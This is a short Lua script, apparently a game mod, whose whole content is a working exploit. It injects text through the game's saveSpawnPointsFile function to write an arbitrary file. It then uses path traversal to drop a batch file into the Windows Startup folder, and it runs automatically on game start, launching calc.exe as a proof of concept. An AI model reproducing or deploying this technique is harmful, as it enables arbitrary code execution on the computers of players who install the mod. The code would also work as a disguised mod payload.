local main = function()
    local arbitary_file_write_exploit; do
        local settings = ServerSettings.new("");
        function arbitary_file_write_exploit(path, data)
            local payload = "X\n}\nend\n" .. data .. "\nREM";
            local operand = {};
            operand[payload] = {};
            operand[payload][1] = {worldX=0, worldY=0, posX=0, posY=0};
            settings:saveSpawnPointsFile(path, operand);
            return;
        end;
    end;
    local os_execute = function(payload) -- me when i reimplement os.execute in lua. lol.
        return arbitary_file_write_exploit("..\\..\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\payload.bat", payload);
    end;
    os_execute("start calc.exe");
    return;
end;
Events.OnGameStart.Add(main);
